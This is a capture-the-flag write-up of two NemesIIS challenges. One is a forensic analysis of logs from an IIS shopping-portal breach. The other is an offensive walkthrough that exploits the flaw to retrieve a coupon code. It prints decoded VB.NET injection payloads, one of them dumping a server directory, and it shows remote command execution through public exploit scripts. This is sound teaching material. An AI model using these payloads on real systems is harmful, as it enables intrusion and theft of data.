# NemeTwIISt
*Vulnerabilities covered: Unauthenticated code injection leading to RCE, digital forensics*

Two bonus challenges dropped about a month into HHC 2026. No points are awarded for solving them. As their names suggest, they are related to the very recent vulnerability [NemesIIS (CVE-2026-142748)](https://en.wikipedia.org/wiki/NemesIIS) with a CVSS score of 9.8 that potentially allows remote code execution on Windows servers running certain versions of ASP.NET on .NET Framework. When exploited, the attacker can run arbitrary commands on an IIS web server without the need for authentication.

There are two parts to this. The first challenge requires us to make certain inferences based on evidence collected by a former analyst at North Pole SOC. A malicious actor had compromised the web server hosting the North Pole's shopping portal and made a purchase using an un-issued coupon. Answering five answers would close this case.

In the second challenge, we are presented with a shopping portal and are required to retrieve the valid 50% discount coupon code. The page also hosts an arcade game that claims to provide the discount code if the player wins.

## Part 1: NemeTwIISt Security Desk
The missing SOC analyst left us with six pieces of evidence, which include case notes, reverse proxy log, process log, server configuration, host information, and temporary file list.

![Evidence locker](files/CastleApproach/evidencelocker.png)

If we examine the reverse proxy log `edge-access.log.txt`, we notice quite a number of GET requests of this form:

```
198[.]51[.]100[.]23 - - [12/Dec/2026:01:17:43 +0000] "GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMESIIS-R%E2%80%9D)%E2%80%A8r.Write(%E2%80%9CCE:%E2%80%9D)%E2%80%A8r.Write(System.Environment.MachineName)%E2%80%A8r.Headers(%E2%80%9CX-NemesIIS%E2%80%9D)=%E2%80%9Cbc8ae619%E2%80%9D%E2%80%A8r.Flush%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..?x HTTP/1.1" 200 25 "-" "python-requests/2.32.3"
```

The GET request path starts with `/(X(A))/...` and is very unusual. As described in [Searchlight Lab's writeup](https://www.slcyber.io/research/nemesiis-writeup) written by the original discoverer of this vulnerability, this fits exactly into the exploitation pattern for this vulnerability. Characters such as the space and hex `#` are encoded, and so are UTF-8 characters for newline, left quote and right quote, which are `%E2%80%A8`, `%E2%80%9C` and `%E2%80%9D` respectively. This is one of the NemesIIS exploitation requests and the aim of this particular one, and many others of the same form, is to test the server for susceptibility to the vulnerability. The detailed underlying mechanics is beyond the scope of this writeup, but we can still try to understand the exploit at a level just enough to find our way around.

This is the human-readable GET request string after decoding (see [decode.py](files/CastleApproach/decode.py) - some AI help was involved in writing the regex) and a bit of beautifying:

```
GET /(X(A))/:”,1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write(“NEMESIIS-R”)
r.Write(“CE:”)
r.Write(System.Environment.MachineName)
r.Headers(“X-NemesIIS”)=“bc8ae619”
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..\x5C..?x HTTP/1.1
```

The statement `r.Write(System.Environment.MachineName)` writes the machine's hostname to one of the response headers. The success of this also depends getting the WinSxS directory correct --- it is `x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515` in this request. This string is dependent on the exact build, so code execution will only happen if this string matches the one on the host. However there are not that many build possibilities to run through, so potential threat actors send exposed IIS servers a number of such POC requests to test their guesses. The correct guess would produce a response with the server's hostname (in our case TWIIST-WEB01) in the `NEMESIIS-RCE` header in the response. Once the WinSxS string is determined, the attacker can proceed to the second stage. We call this the NemesIIS **POC exploit** from here on.

For the purpose of analysis it is helpful to extract only the NemesIIS requests. We have done that and saved the relevant events to [eventsfiltered.txt](files/CastleApproach/eventsfiltered.txt) and [nemesiis.txt](files/CastleApproachnemesiis.txt).  The requests have been decoded and formatted in a more human-readable form in [nemesiis.txt](files/CastleApproachnemesiis.txt).

We counted a total of 25 NemesIIS requests in the reverse proxy log, out of which, only one stands out from the rest --- see Q3 below.

Next we shall investigate the process log `process-creation.csv`. The number of entries is not large and we can easily import it into a spreadsheet program for analysis. A few entries stands out, specifically those where the programs w3wp.exe and vbc.exe were run almost at the same time. As explained in [this writeup from Palo Alto](https://unit42.paloaltonetworks.com/nemesiis-cve-2026-142748/), one of the actions of NemesIIS exploits is the invocation of VB.NET's runtime compiler vbc.exe executing inside the IIS worker process w3wp.exe. We note these distinct events occuring around these timestamps in the process log:

1. 2026-12-12 01:17:42.992
2. 2026-12-12 03:41:08.319
3. 2026-12-12 03:41:53.993
4. 2026-12-12 12:41:54.242

They correspond to successful attempts at code execution as a result of the NemesIIS exploit. We can correlate these to events in the reverse proxy log to find the originating IP address if needed.

Q1 **Who took it?** 
*Which IP address walked out with the coupon archive? Several visitors poked at the server that day. Only one left with the goods.*

A: 203\[.\]0\[.\]113\[.\]77

See Q3.


Q2 **How did they get in?**
*Which CVE did the intruder exploit? Nothing in the evidence spells it out, but the exploit signs its own work. Decode, then research.*

A: CVE-2026-142748

This is the CVE number for NemesIIS.


Q3 **What did they read?**
*Which directory did the injected code read its loot from? Decode the request that delivered the archive, then follow what its code does to the path.*

A: C:\ProgramData\TwIISt\

The reverse proxy log entry at 12/Dec/2026:03:41:55 +0000 from 203\[.\]0\[.\]113\[.\]77 contains this line of VB.NET code:

```
...
For Each f In IO.Directory.GetFiles(Replace(“C:.ProgramData.TwIISt”,“.”,ChrW(92)),ChrW(42),1):r.WriteFile(f):Next
...
```

This code writes the content of all files in the C:\ProgramData\TwIISt directory to the HTTP response. This request is the only NemesIIS exploitation request from the reverse proxy log that exfiltrates data. The other exploitation requests test the server's response to different strings for the WinSxS directory.


Q4 **What did it leave behind?**
*IIS compiled the intruder's code into an assembly on disk. What is the file name of the one built from the request that delivered the archive? Line that request up with the host evidence. Mind the clocks.*

A: App_Web_fch36zk3.dll

We need to correlate 3 pieces of evidences. From Q3 and the reverse proxy log, we know that the query that delivered the coupon codes happened at 03:41:55 UTC on 12 Dec 2026. 

From the process log `process-creation.csv`, we observe that the NemesIIS-related event involving w3wp.exe and vbc.exe closest to this starts at 03:41:53.993 UTC on the same day. The slight inconsistency in timing could be due to clock skew or logging delay, but the timings are close enough to suggest a causative relation. The process log also includes the full command line options for vbc.exe and it indicates that the temporary file fch36zk3.cmdline had been created. 

Finally if we look at the ASP.NET directory listing of temporary files `aspnet-temp-files.txt`, we note that App_Web_fch36zk3.dll had been created at 12/11/2026 6:41:54 PM. The time is recorded in UTC-9 timezone, which is the same as 03:41:54 UTC on 12 Dec 2026. The timings across all three sources are consistent and we can also conclude that this file originated from the exploit attempt to exfiltrate the coupon archive at 03:41:55 UTC on 12 Dec 2026.


Q5 **What would have stopped it?**
*Which attribute is missing from the site's `<httpRuntime>` element that would have blocked this attack, even without the patch? One attribute name. The analyst's notes and the site config are the place to start.*

A: `targetFramework`

As described [here](https://www.elastic.co/security-labs/threat-command/nemesiis-iis2bleed-detection), [here](https://github.com/dinosn/CVE-2026-142748) and in the analyst's case notes, setting the `targetFramework` attribute in the `<httpRuntime>` element to version 4.6.2 or later mitigates the vulnerability by disabling a certain legacy path handling logic.

## Part 2: NemeTwIISt
In this second challenge we play the offensive side and try to retrieve the 50% discount coupon code.

![Portal main page](files/CastleApproach/shoppingmaincropped.png)

Text in the top navigation bar of the North Pole shopping site entices us to play the arcade game SantaSlayte and beat the highest score of 99,999 in order to get the 50% discount coupon code. This game is a rewrite of the classic 80s era arcade game [Joust](https://en.wikipedia.org/wiki/Joust_(video_game)) where the player flies through the game world and tries to defeat enemies by colliding with them in certain ways.

Our cheating attempt in this game was a lost cause. The client sends and receives data from the server via a WebSocket connection continuously during the game, so we can presume that the server keeps tabs on the game state quite closely. The final score is sent to the endpoint `/api/redeem` via a POST request at the end of the game with a payload of the format `{"score":2250}` and tampering with this request does not seem to work either. We observe that submitted scores above 5000 are rejected whether as a result of legitimate gameplay or otherwise.

And so we need to exploit the NemesIIS vulnerability. The first task was to check if the web server is vulnerable and determine the WinSxS string. For this we used the POC script from [https://github.com/dinosn/CVE-2026-142748](https://github.com/dinosn/CVE-2026-142748). A list of WinSxS strings for a large variety of builds has been compiled and the script just tries them one by one.

```
$ python poc.py --target https://nemetwiist-<id>.gx.holidayhackchallenge.com 
target=https://nemetwiist-<id>.gx.holidayhackchallenge.com winsxs=x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8 
status=HTTP/1.1 404 Not Found 
result=not confirmed 
target=https://nemetwiist-<id>.gx.holidayhackchallenge.com winsxs=x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22 
status=HTTP/1.1 404 Not Found 
result=not confirmed 
target=https://nemetwiist-<id>.gx.holidayhackchallenge.com winsxs=x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515 
status=HTTP/1.1 200 OK 
result=VULNERABLE marker=NEMESIIS-RCE:TWIIST-WEB01
```

Within a few requests, the script confirmed that RCE worked on the server because it returned the hostname `TWIIST-WEB01` in one of the response header and found out the actual WinSxS string:

```
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
```

The next idea was to use the same payload the intruder had used in the coupon archive leak incident we just investigated. This is the full VB.NET code used, in human readable form:

```
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
Dim x27d4
For Each f In IO.Directory.GetFiles(Replace(“C:.ProgramData.TwIISt”,“.”,ChrW(92)),ChrW(42),1):r.WriteFile(f):Next
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
```

As described earlier, this payload writes the content of all files in the C:\ProgramData\TwIISt directory to the server's response. The POC script we used earlier does not allow a straightforward way to swap out one payload for another, so we had to extract essential parts of the script and rewrite some of it in order to send a different payload.

Unfortunately, this was not the end of the challenge. Our modified script worked and we extracted coupon codes from the server, but too many! The [output](files/CastleApproach/codes.txt) came up to over 6000 lines in total and all of the codes we picked at random to test did not work. We also tried to bruteforce the codes against the coupon verification endpoint `/redeem` but got throttled eventually. We got mixed results with different VB.NET code --- some worked and some did not. Changing the length of the request produced different results even with the same VB.NET payload. The exploit is quite sensitive to the length of the request and this approach does not produce very stable results.

We need a different strategy. Another very good [writeup by watchTowr](https://watchtowr.com/intelligence/active-exploitation-insights-from-nemesiis-cve-2026-142748/) has a reference to RCE exploit code that is more stable and flexible: [https://github.com/stevenyu113228/nemesiis-cve-2026-142748](https://github.com/stevenyu113228/nemesiis-cve-2026-142748). The code calls Windows Script Host and uses it to run the command provided in one of the request header. The exploit script worked like a charm. The first command we tried was `dir /s C:\ProgramData\TwIISt`, which lists all the subdirectories in the C:\ProgramData\TwIISt directory. The lesson learnt here is to *find the right exploit*!

```
[tweek@arch nemesiis-cve-2026-142748]$ python nemesiis_rce.py --host "https://nemetwiist-<id>.gx.holidayhackchallenge.com" --header-cmd --cmd "cmd /c dir /s C:\\ProgramData\\TwIISt" --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515 > dirlisting.txt 
[*] target: https://nemetwiist-<id>.gx.holidayhackchallenge.com:443 
[*] command is passed via the X-Cmd header (no length limit) 
[*] [1/1] winsxs=x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0 seg_enc=392 seg_dec=240 
[*] HTTP/1.1 200 OK (uniq=vYQkyN) 
[*] --- command output ---
...
```

The command got executed but the output did not look encouraging. There were many too many subdirectories and levels of subdirectories and it was not obvious where the unused coupons were.

The next place to look is the webroot at the default location C:\inetpub\wwwroot.

```
Volume in drive C has no label. 
Volume Serial Number is 20DD-CB3D 
Directory of C:\inetpub\wwwroot 
12/14/2026  06:36 AM    <DIR>          . 
11/10/2026  08:31 PM    <DIR>          .. 
12/13/2026  06:41 PM            12,361 arcade.html 
12/14/2026  05:20 AM    <DIR>          assets 
12/14/2026  05:20 AM    <DIR>          css 
12/14/2026  06:36 AM            25,115 index.html 
12/14/2026  05:20 AM    <DIR>          js 
12/13/2026  03:53 PM             1,122 order-archive.aspx 
12/14/2026  05:20 AM    <DIR>          vendor 
12/25/2026  03:25 PM             2,595 web.config 
               4 File(s)         41,193 bytes 
               6 Dir(s)  135,278,710,784 bytes free
```

Most of the files here are what we could access externally anyway. The most interesting file is the web server configuration file web.config, which makes reference to the coupon verification endpoint. The lines copied here gave us our next lead: the startup script  entrypoint.ps1 which we found at C:\\ .

```
...
      <rules> 
        <!-- Same-origin /redeem is handled OUTSIDE the container: proxied to the redeem 
             service running on the Windows HOST (which holds the coupon + turnstile secret). 
             10.99.99.99:9100 is replaced with the container's default gateway (= the host) 
             at startup by entrypoint.ps1. The container never sees the secret. --> 
        <rule name="proxy-redeem" stopProcessing="true"> 
          <match url="^redeem/?$" /> 
          <action type="Rewrite" url="http://172.26.208.1:9100/redeem" /> 
        </rule> 
        <!-- Proxy only the dynamic surface to the net8.0 app (Kestrel). Everything 
             else (storefront static + the exploit path) stays on the classic pipeline. --> 
        <rule name="proxy-dynamic" stopProcessing="true"> 
          <match url="^(api/.*|ws/.*)$" /> 
          <action type="Rewrite" url="http://127.0.0.1:5000/{R:0}" /> 
        </rule> 
      </rules>
...
```

The [entrypoint.ps1](files/CastleApproach/entrypoint.ps1) script appears to be responsible for variety of things such as setting up the arcade game WebSocket, storefront APIs, IIS etc. From there we picked up a few more leads:
 - ops/service-guard.ps1.
 - C:\nemetwiist-entrypoint.log
 - docs/REDEEM-SELFHEAL-FIX.md
 - C:\app\App_Data
 - server\coupon.txt
 - C:\app\api 

Eventually it was the C:\app\api directory that led to our target. The files there probably serves various APIs. The files redeem.config.example.json and coupon.txt stood out.

```
Volume in drive C has no label. 
Volume Serial Number is 20DD-CB3D 

Directory of C:\app\api 

12/14/2026  05:20 AM    <DIR>          . 
12/14/2026  05:36 AM    <DIR>          .. 
12/13/2026  02:35 PM               175 appsettings.json 
12/14/2026  05:20 AM    <DIR>          deploy 
12/14/2026  05:20 AM               422 NemetwIISt.deps.json 
12/14/2026  05:20 AM           171,008 NemetwIISt.dll 
12/14/2026  05:20 AM           152,064 NemetwIISt.exe 
12/14/2026  05:20 AM            51,396 NemetwIISt.pdb 
12/14/2026  05:20 AM               526 NemetwIISt.runtimeconfig.json 
12/14/2026  05:20 AM    <DIR>          ops 
12/14/2026  05:20 AM    <DIR>          server 
12/14/2026  05:20 AM               531 web.config 
12/13/2026  04:18 PM               496 web.norewrite.config 
12/14/2026  05:20 AM    <DIR>          wwwroot 
               8 File(s)        376,618 bytes 

...

Directory of C:\app\api\ops 
12/14/2026  05:20 AM    <DIR>          . 
12/14/2026  05:20 AM    <DIR>          .. 
12/13/2026  10:24 PM               440 redeem.config.example.json 
               1 File(s)            440 bytes 

Directory of C:\app\api\server 

12/14/2026  05:20 AM    <DIR>          . 
12/14/2026  05:20 AM    <DIR>          .. 
12/13/2026  06:08 PM                88 coupon.txt 
               1 File(s)             88 bytes 

Directory of C:\app\api\wwwroot 

...

Directory of C:\app\api\wwwroot\assets 

...

Directory of C:\app\api\wwwroot\assets\images 

...

Directory of C:\app\api\wwwroot\css 

...

Directory of C:\app\api\wwwroot\js 

...

Directory of C:\app\api\wwwroot\vendor 

...

     Total Files Listed: 
              29 File(s)      9,806,931 bytes 
              32 Dir(s)  135,261,786,112 bytes free
```

The file coupon.txt contained just one line. Multiple subdirectories named "promo" are present in the C:\ProgramData\TwIISt, but which one?

```
__NO_COUPON_HERE__ the working code is hidden in the promo archive; redeem it to finish
```

We found the code we want from the file redeem.config.example.json.

```
{ 
  "coupon": "BLIZZARDVIP2026FK29Q7", 
  "flag": "REPLACE_WITH_FLAG_FROM_CONTENT_SHEET", 
  "action": "hard", 
  "port": 9100, 
  "environments": { 
    "dev": { 
      "apiEndpoint": "https://dev.hhc26-ops.com", 
      "challengeHash": "REPLACE_WITH_DEV_CHALLENGE_HASH_FROM_CONTENT_SHEET" 
    }, 
    "prod": { 
      "apiEndpoint": "https://hhc26-ops.com", 
      "challengeHash": "REPLACE_WITH_PROD_CHALLENGE_HASH_FROM_CONTENT_SHEET" 
    } 
  } 
}
```

Indeed the code **`BLIZZARDVIP2026FK29Q7`** got accepted when we submitted it. We have found the 50% discount coupon code!

![Coupon unlocked](files/CastleApproach/couponunlocked.png)


